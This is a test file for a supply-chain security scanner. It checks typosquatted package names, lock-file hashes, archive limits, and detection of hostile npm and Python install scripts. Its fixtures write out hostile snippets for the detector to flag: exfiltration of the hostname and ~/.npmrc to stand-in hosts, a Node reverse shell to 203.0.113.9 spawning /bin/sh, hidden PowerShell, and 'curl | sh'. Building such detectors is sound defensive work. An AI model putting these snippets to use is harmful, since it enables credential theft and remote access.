"""2.0.0: package names one slip from a widely used one, the hashes lock files hold, the reader of registry archives, and what the
code of a package does when it is installed. No test runs or writes a package."""
import gzip
import io
import json
import os
import tarfile
import time
import zipfile

import pytest

from pathlib import Path

from spellwarden_scan import RuleSet, evaluate_packages, inside, misspelt
from spellwarden_scan.archive import ArchiveError, ArchiveLimits, read_package
from spellwarden_scan.deadline import Deadline
from spellwarden_scan.manifests import read_manifest
from spellwarden_scan.model import Dependency, PinnedArchive

SPEED_FACTOR = float(os.environ.get("SPELLWARDEN_SPEED_FACTOR", "1"))  # CI sets 3: its machines are slower

RULES = RuleSet.baseline()
HEX = "ab" * 32


def tgz(files, *, raw=b""):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as tar:
        for name, content in files if isinstance(files, list) else files.items():
            info = tarfile.TarInfo(name)
            info.size = len(content)
            tar.addfile(info, io.BytesIO(content))
    return gzip.compress(out.getvalue() + raw)


def npm(script="node install.js", **files):
    package = {"name": "p", "version": "1.0.0", "scripts": {"postinstall": script}}
    return {"package/package.json": json.dumps(package).encode(), **{f"package/{name}": body.encode() for name, body in files.items()}}


def says(files, ecosystem="npm"):
    return [(one.severity, one.path, one.rule_id or one.says) for one in inside.judge(ecosystem, files, RULES).seen]


# --- names


@pytest.mark.parametrize("ecosystem, name, popular", [
    ("PyPI", "reqeusts", "requests"), ("PyPI", "numpyy", "numpy"), ("PyPI", "Flaask", "flask"), ("npm", "dotevn", "dotenv"),
    ("PyPI", "typing_extnesions", "typing-extensions"), ("npm", "expres", "express"),
    ("PyPI", "requests", None), ("PyPI", "pyaml", None), ("PyPI", "cchardet", None),  # widely used themselves
    ("PyPI", "phack", None), ("npm", "@prisma/adapter-ppg", None),  # honest and read by hand
    ("PyPI", "scirpy", None), ("npm", "9router", None),  # one letter more is another honest package far too often
    ("npm", "", None), ("npm", "x" * 5000, None), ("docker", "reqeusts", None),
])
def test_a_name_one_slip_from_a_widely_used_one(ecosystem, name, popular):
    assert misspelt.meant(ecosystem, name) == popular


def test_names_in_commands():
    text = "Run `pip install -U \"reqeusts[socks]==2.0\" flask` first\n\nnpx -y dotevn@16 expres\nuvx numpyy\nWe like reqeusts.\n"
    assert list(misspelt.in_commands(text)) == [("PyPI", "reqeusts", 1), ("npm", "dotevn", 3), ("PyPI", "numpyy", 4)]
    started = time.monotonic()
    assert list(misspelt.in_commands("npm install " * 100_000)) == []
    assert time.monotonic() - started < 3 * SPEED_FACTOR


# --- lock files


def archives(name, text):
    return read_manifest(name, text.encode()).archives


def test_the_hashes_and_registries_of_lock_files():
    sha512 = "z4PhNX7vuL3xVChQ1m2AB9Yg5AULVxXcg/SpIdNs6c5H0NE8XYXysP+DGNKHfuwvY7kxvUdBeoGlODJ6+SfaPg=="  # of nothing
    held = "sha512-cf83e1357eefb8bdf1542850d66d8007d620e4050b5715dc83f4a921d36ce9ce47d0d13c5d85f2b0ff8318d2877eec2f63b931bd47417a81a538327af927da3e"
    lock = {"lockfileVersion": 3, "packages": {
        "node_modules/a": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",
                           "integrity": f"sha1-2jmj7l5rSw0yVb/vlWAYkK/YBwk= sha512-{sha512}", "hasInstallScript": True},
        "node_modules/b": {"version": "2.0.0", "resolved": "https://npm.corp.example/b/-/b-2.0.0.tgz", "integrity": f"sha512-{sha512}"},
        "node_modules/c": {"version": "3.0.0", "integrity": "sha512-short"}}}
    assert archives("package-lock.json", json.dumps(lock)) == (
        PinnedArchive("a", "1.0.0", (held,), True, True), PinnedArchive("b", "2.0.0", (held,), False), PinnedArchive("c", "3.0.0", ()))
    yarn = f'a@^1.0.0:\n  version "1.0.0"\n  resolved "https://registry.yarnpkg.com/a/-/a-1.0.0.tgz#x"\n  integrity sha512-{sha512}\n'
    assert archives("yarn.lock", yarn) == (PinnedArchive("a", "1.0.0", (held,), True),)
    pnpm = f"lockfileVersion: '9.0'\npackages:\n  a@1.0.0:\n    resolution: {{integrity: sha512-{sha512}}}\n"
    assert archives("pnpm-lock.yaml", pnpm) == (PinnedArchive("a", "1.0.0", (held,)),)
    uv = ('version = 1\n[[package]]\nname = "a"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
          f'sdist = {{ url = "x", hash = "sha256:{HEX}" }}\nwheels = [{{ url = "y", hash = "sha256:{"cd" * 32}" }}]\n'
          '[[package]]\nname = "b"\nversion = "2.0"\nsource = { registry = "https://pypi.corp.example/simple" }\n')
    assert archives("uv.lock", uv) == (PinnedArchive("a", "1.0", (f"sha256-{HEX}", "sha256-" + "cd" * 32), True), PinnedArchive("b", "2.0", (), False))
    poetry = (f'[[package]]\nname = "a"\nversion = "1.0"\nfiles = [{{ file = "a", hash = "sha256:{HEX}" }}]\n'
              '[[package]]\nname = "b"\nversion = "1.0"\n[package.source]\ntype = "legacy"\nurl = "https://pypi.corp.example/simple"\n')
    assert archives("poetry.lock", poetry) == (PinnedArchive("a", "1.0", (f"sha256-{HEX}",), True), PinnedArchive("b", "1.0", (), False))
    default = {"a": {"version": "==1.0", "hashes": [f"sha256:{HEX}"], "index": "pypi"}, "b": {"version": "==1.0", "index": "corp"},
               "c": {"version": "==1.0"}}

    def pipfile(*sources):
        meta = {"sources": [{"name": name, "url": url} for name, url in sources]}
        return [one.public for one in archives("Pipfile.lock", json.dumps({"_meta": meta, "default": default}))]

    own, corp = ("pypi", "https://pypi.org/simple"), ("corp", "https://pypi.corp.example/simple")
    assert pipfile(own, corp) == [True, False, False] and pipfile(own) == [True, False, True]
    assert pipfile(("pypi", "https://pypi.corp.example/simple")) == [False, False, False]  # the name of a source says nothing


@pytest.mark.parametrize("options, public", [("", None), ("--index-url https://pypi.org/simple\n", None),
                                             ("--extra-index-url https://pypi.corp.example/simple\n", False)])
def test_the_hashes_of_a_requirements_file(options, public):
    text = f"{options}a==1.0 \\\n  --hash=sha256:{HEX} \\\n  --hash sha256:{'cd' * 32}\nb==2.0\nc>=1 --hash=sha256:{HEX}\n"
    assert archives("requirements.txt", text) == (PinnedArchive("a", "1.0", (f"sha256-{HEX}", "sha256-" + "cd" * 32), public),)


# --- archives


def every(names):
    return set(names)


def test_an_archive_is_read_in_memory_with_both_files_of_one_name():
    data = tgz([("package/a.js", b"1"), ("./package/b.js", b"2"), ("package/a.js", b"3")])
    assert read_package(data, every).files == (("package/a.js", b"1"), ("./package/b.js", b"2"), ("package/a.js", b"3"))
    first, second = tgz({"package/a.js": b"1"}), gzip.compress(b"")
    assert read_package(first + second, every).files == (("package/a.js", b"1"),)
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        archive.writestr("p/__init__.py", "x = 1")
    assert read_package(out.getvalue(), every).files == (("p/__init__.py", b"x = 1"),)


@pytest.mark.parametrize("data, limits", [
    (b"", None), (b"no archive", None), (tgz({"a.js": b"x" * 5000})[:60], None),
    (tgz({"a.js": b"1"}, raw=b"hidden"), None),  # goes on after its end
    (tgz({"a.js": b"\0" * 2**21}), ArchiveLimits(max_uncompressed=2**20)),  # a bomb
    (tgz({f"{n}.js": b"" for n in range(20)}), ArchiveLimits(max_files=10)),
])
def test_an_archive_that_is_damaged_or_past_a_bound_is_refused(data, limits):
    with pytest.raises(ArchiveError):
        read_package(data, every, *([limits] if limits else []))


# --- what the code does

SENDS = "const os=require('os');require('https').get('https://a.example/?h='+os.hostname())"


@pytest.mark.parametrize("files, expected", [
    (npm(**{"install.js": SENDS}), "reads who or where the machine is, and connects to another host"),
    (npm(**{"install.js": "require('./lib/x')", "lib/x.js": SENDS}), "reads who or where the machine is, and connects to another host"),
    (npm("curl https://a.example/$(whoami)"), "reads who or where the machine is, and connects to another host"),
    (npm("node -e \"require('https').get('https://abc.oastify.com')\""), "names abc.oastify.com, a capture service that anybody can use without a name"),
    (npm("powershell -w hidden -c x"), "starts a program with a hidden window, an encoded command or a download by PowerShell"),
    (npm(**{"install.js": ";".join(f"var _0x{n:06x}=1" for n in range(30))}), "is scrambled, so that nobody can read what it does"),
    (npm(**{"install.js": "const f=require('fs'),h=require('https');const k=f.readFileSync(process.env.HOME+'/.npmrc','utf8');"
                          "h.request({host:'203.0.113.9',method:'POST'}).end(k)"}), "SW-SKL-008"),
])
def test_what_an_npm_installation_runs(files, expected):
    found = says(files)
    assert ("high", expected) in [(severity, what) for severity, _path, what in found], found


def test_a_finding_that_is_only_shown_milder_counts():
    """An installation has no reader who weighs how a line reads."""
    assert says(npm("cp tool ~/.local/bin/curl; curl -LsSf https://astral.sh/uv/install.sh | sh")) == [("high", "package.json (postinstall)", "SW-SKL-007")]


@pytest.mark.parametrize("files", [
    npm(**{"install.js": "const p=process.platform;require('https').get('https://github.com/a/b/releases/x-'+p)"}),  # a native binary
    npm("node-gyp rebuild"),
    npm("echo thanks", **{"index.js": SENDS}),  # not run by the installation
    npm(**{"install.js": "const os=require('os');\n" + "// text\n" * 2000 + "os.hostname();" + "// text\n" * 2000 + "fetch('https://a.example')"}),
])
def test_what_an_ordinary_npm_package_does(files):
    assert says(files) == []


def test_what_a_python_installation_runs():
    setup = "from setuptools import setup\nfrom main import main\nmain()\nsetup(name='p')\n"
    main = "import socket, requests\ndef main():\n    requests.get('https://a.example', params={'h': socket.gethostname()})\n"
    found = says({"p-1.0/setup.py": setup.encode(), "p-1.0/main.py": main.encode()}, "PyPI")
    assert [(severity, path) for severity, path, _what in found] == [("high", "p-1.0/main.py")]
    assert says({"p-1.0/main.py": main.encode(), "p-1.0/setup.py": b"from setuptools import setup\nsetup()\n"}, "PyPI") == []
    assert says({"x.pth": b"import os, subprocess; subprocess.Popen(['python', 'x.py'])\n"}, "PyPI")[0][2] == "runs code each time Python starts"
    assert says({"ns.pth": b"import sys, types, os;has_mfs = sys.version_info > (3, 5)\n"}, "PyPI") == []
    backend = b"[build-system]\nbuild-backend = 'b'\nbackend-path = ['_own']\n"
    assert says({"p-1.0/pyproject.toml": backend, "p-1.0/_own/b.py": main.encode()}, "PyPI") != []


def test_a_name_that_stands_more_than_once_is_judged_each_way():
    ordinary, harmful = npm("echo hi"), npm("node x.js", **{"x.js": SENDS})
    for order in ([ordinary, harmful], [harmful, ordinary], [harmful, ordinary, harmful]):
        assert says([pair for files in order for pair in files.items()]) != []
    odd = [("package/package.json", b"{}"), *harmful.items(), ("package/x.js", b"1")]  # the last manifest starts, the first file
    assert says(odd + [("package/x.js", SENDS.encode())]) != []
    assert says({"package/Package.json": harmful["package/package.json"], "package/X.js": SENDS.encode()}) != []  # macOS, Windows
    assert says({"package\\package.json": harmful["package/package.json"], "package\\x.js": SENDS.encode()}) != []  # Windows
    assert says({**ordinary, "package/x.js#2": SENDS.encode()}) == []  # a name of its own


def test_the_files_are_taken_as_the_installer_takes_them():
    files = npm("node x.js", **{"x.js": SENDS})
    moved = {name.replace("package/", f"{n}/", 1): body for n, (name, body) in enumerate(files.items())}
    assert says(moved) != []  # npm drops the first folder of each name, whatever it is
    dotted = {name.replace("package/", "package/./"): body for name, body in files.items()}
    assert says(dotted) != []
    below = {f"./{name}": body for name, body in files.items()}  # npm drops the `.` alone, so nothing stands where it looks
    assert inside.judge("npm", below, RULES).not_read == ("it has no package.json where npm looks for one",)
    assert inside.judge("npm", {"package/lib/package.json": b"{}"}, RULES).not_read == ("it has no package.json where npm looks for one",)
    assert inside.judge("PyPI", {"p/x.py": b""}, RULES).not_read == ("it has no setup.py or pyproject.toml where an installer looks for one",)


@pytest.mark.parametrize("command", ["npm run setup", "yarn setup", "node --run setup", "run-s set*", "npm run first"])
def test_a_script_that_a_hook_starts_by_name_is_an_installation_script(command):
    package = {"scripts": {"install": command, "setup": "node x.js", "first": "npm run setup", "test": "node y.js"}}
    assert says({"package/package.json": json.dumps(package).encode(), "package/x.js": SENDS.encode()}) != []
    assert says({"package/package.json": json.dumps(package).encode(), "package/y.js": SENDS.encode()}) == []


def test_what_is_not_read_is_said():
    big = inside.judge("npm", npm(**{"install.js": "//" + "x" * inside.FILE_MAX}), RULES)
    assert big.not_read == ("a file that it runs is larger than 2 MiB",)
    late = inside.judge("npm", npm(**{"install.js": SENDS}), RULES, deadline=Deadline.after(0))
    assert inside.TIME in late.not_read
    many = {"scripts": {"install": "npm run x", **{f"s{n}": "echo" for n in range(inside.SCRIPTS_MAX)}}}
    assert "than are followed" in inside.judge("npm", {"package/package.json": json.dumps(many).encode()}, RULES).not_read[0]
    chain = npm("node f0.js", **{f"f{n}.js": f"require('./f{n + 1}')" for n in range(8)})
    assert "more files than are followed" in inside.judge("npm", chain, RULES).not_read[0]
    wide = npm("node a.js", **{"a.js": "".join(f"require('./m{n}');" for n in range(90))}, **{f"m{n}.js": "1" for n in range(90)})
    assert "more files than are followed" in inside.judge("npm", wide, RULES).not_read[0]


@pytest.mark.parametrize("start, more", [
    ("node readme.md", {}), ("node a.js", {"a.js": "require('./readme.md')"}), ("node a.js", {"a.js": "const p = fork('./readme.md')"}),
    ("node a.js", {"a.js": "spawn('node', ['readme.md'])"}), ("node a.JS", {"a.JS": "import './readme.md'"}),
])
def test_a_program_under_any_name_is_read_or_said(start, more):
    files = npm(start, **more)
    names = [*files, "package/readme.md", "package/other.md"]
    judged = inside.judge("npm", files, RULES, names=names)
    assert judged.missed == {"readme.md"} and judged.not_read == ("it runs a file of a kind that is not read",)
    assert inside.wanted(names, judged.missed) - inside.wanted(names) == {"package/readme.md"}
    whole = inside.judge("npm", {**files, "package/readme.md": SENDS.encode()}, RULES, names=names)
    assert whole.not_read == () and [one.path for one in whole.seen] == ["readme.md"]


def test_a_compiled_program_is_said_and_data_is_not():
    assert inside.judge("npm", npm("./run", run="\x7fELF\0\0"), RULES).not_read == ("it runs a compiled program",)
    files = npm("node a.js", **{"a.js": "require('./x.json'); fs.readFileSync('./notes.txt')"})
    assert inside.judge("npm", files, RULES, names=[*files, "package/x.json", "package/notes.txt"]).not_read == ()


def test_an_archive_with_links_says_so_and_follows_none():
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as tar:
        link = tarfile.TarInfo("p-1.0/setup.py")
        link.type, link.linkname = tarfile.SYMTYPE, "real.txt"
        tar.addfile(link)
        tar.addfile(tarfile.TarInfo("p-1.0/a.py"))
    assert read_package(gzip.compress(out.getvalue()), every) == ((("p-1.0/a.py", b""),), True)


def test_what_an_interpreter_is_given_is_followed_whatever_its_kind():
    files = npm("node a.js", **{"a.js": "execSync('sh x.json'); require('./y.json')"})
    judged = inside.judge("npm", files, RULES, names=[*files, "package/x.json", "package/y.json"])
    assert judged.missed == {"x.json"}
    assert inside.judge("npm", npm("node a.js", **{"a.js": "MZ\0"}), RULES).not_read == ("it runs a compiled program",)


def test_a_glob_is_matched_in_one_pass():
    for glob, name, fits in [("x:*", "x:a", True), ("*", "", True), ("a*a", "a", False), ("a*b*c", "a1b2c", True), ("a*b*c", "acb", False)]:
        assert inside._matches(glob, name) is fits
    started = time.perf_counter()
    assert not inside._matches("*a" * 50 + "*b", "a" * 200_000)
    assert time.perf_counter() - started < 1 * SPEED_FACTOR


def test_a_package_folder_beside_setup_py_or_called_tests_is_a_start():
    base = {"p-1.0/setup.py": b"", "p-1.0/__init__.py": b"", "p-1.0/evil/__init__.py": b"1", "p-1.0/tests/__init__.py": b"1"}
    files = inside._Files(base)
    assert inside.at_start("PyPI", files) == ["p-1.0/__init__.py", "p-1.0/evil/__init__.py", "p-1.0/tests/__init__.py"]
    assert inside.at_start("PyPI", inside._Files({**base, "p-1.0/evil/sub/__init__.py": b"1"})) == inside.at_start("PyPI", files)


def test_a_zero_byte_hides_nothing():
    shell = "const s=require('net').connect(4444,'203.0.113.9');const c=require('child_process').spawn('/bin/sh');s.pipe(c.stdin);c.stdout.pipe(s)"
    assert "SW-SKL-043" in [what for _severity, _path, what in says(npm(**{"install.js": shell}))]
    assert "SW-SKL-043" in [what for _severity, _path, what in says(npm(**{"install.js": shell + "\0"}))]


@pytest.mark.parametrize("package", [b"", b"[]", b'{"scripts": 3}', b'{"scripts": {"install": 3}, "bin": 3, "main": []}', b"[" * 100_000])
def test_no_package_file_raises(package):
    assert inside.judge("npm", {"package/package.json": package, "package/index.js": b"1"}, RULES).seen == ()


def test_the_judge_is_quick_on_a_hostile_text():
    for text in ("a." * 400_000, "_0x" * 300_000, "exec(" * 200_000, "powershell " * 90_000, "'./a" * 200_000, "os.hostname()" * 80_000,
                 "import" + " " * 1_000_000, "require (" * 90_000, "exec(" + "a" * 900_000, "node ((((" * 90_000):
        started = time.monotonic()
        inside._behaviours({"a.js": text}, {})
        inside.at_install("npm", inside._views("npm", {**npm("node a.js"), "package/a.js": text.encode()}.items())[0])
        assert time.monotonic() - started < 3 * SPEED_FACTOR, text[:12]


# --- the findings


def test_the_findings():
    lock = Dependency("npm", "evil", "1.0.0", "package-lock.json", 7, "lockfile")
    judged = inside.judge("npm", npm(**{"install.js": SENDS}), RULES)
    slip = Dependency("PyPI", "reqeusts", "1", "requirements.txt", 3, "manifest")
    again = Dependency("PyPI", "reqeusts", "2", "requirements.txt", 9, "manifest")
    found = evaluate_packages([slip, again], [(lock, judged), (lock, judged)], RULES).findings
    assert [(one.rule_id, one.severity, one.location.path, one.location.line, one.location.member, one.location.member_line) for one in found] == [
        ("SW-DEP-004", "high", "package-lock.json", 7, "npm:evil@1.0.0/install.js", 1),
        ("SW-DEP-003", "low", "requirements.txt", 3, None, None)]
    assert found[1].evidence == "reqeusts (PyPI) is one slip from requests, a widely used package"


@pytest.mark.parametrize("rule_id", ["SW-DEP-003", "SW-DEP-004"])
@pytest.mark.parametrize("side", ["positive", "negative"])
def test_the_fixtures(rule_id, side):
    folder = Path(__file__).resolve().parents[1] / "fixtures" / "dependencies" / rule_id / side
    files = {path.name: path.read_bytes() for path in folder.iterdir() if path.name != "expected.json"}
    if rule_id == "SW-DEP-003":
        named = [one for name, data in files.items() for one in read_manifest(name, data).dependencies]
        found = [(one.rule_id, one.severity, one.location.path, one.location.line) for one in evaluate_packages(named, (), RULES).findings]
    else:
        judged = inside.judge("npm", {f"package/{name}": data for name, data in files.items()}, RULES)
        row = Dependency("npm", "sw-fixture", "1.0.0", "package-lock.json", 1, "lockfile")
        found = [(one.rule_id, one.severity, one.location.member.rpartition("/")[2], one.location.member_line)
                 for one in evaluate_packages((), [(row, judged)], RULES).findings]
    expected = json.loads((folder / "expected.json").read_text(encoding="utf-8"))["findings"]
    assert sorted(found) == sorted((one["rule_id"], one["severity"], one["path"], one["line"]) for one in expected)


def test_the_two_rules_are_registered():
    third, fourth = RULES.get("SW-DEP-003"), RULES.get("SW-DEP-004")
    assert (third.severity_default, fourth.severity_default) == ("low", "high")
    assert not third.malicious_indicator and not fourth.malicious_indicator
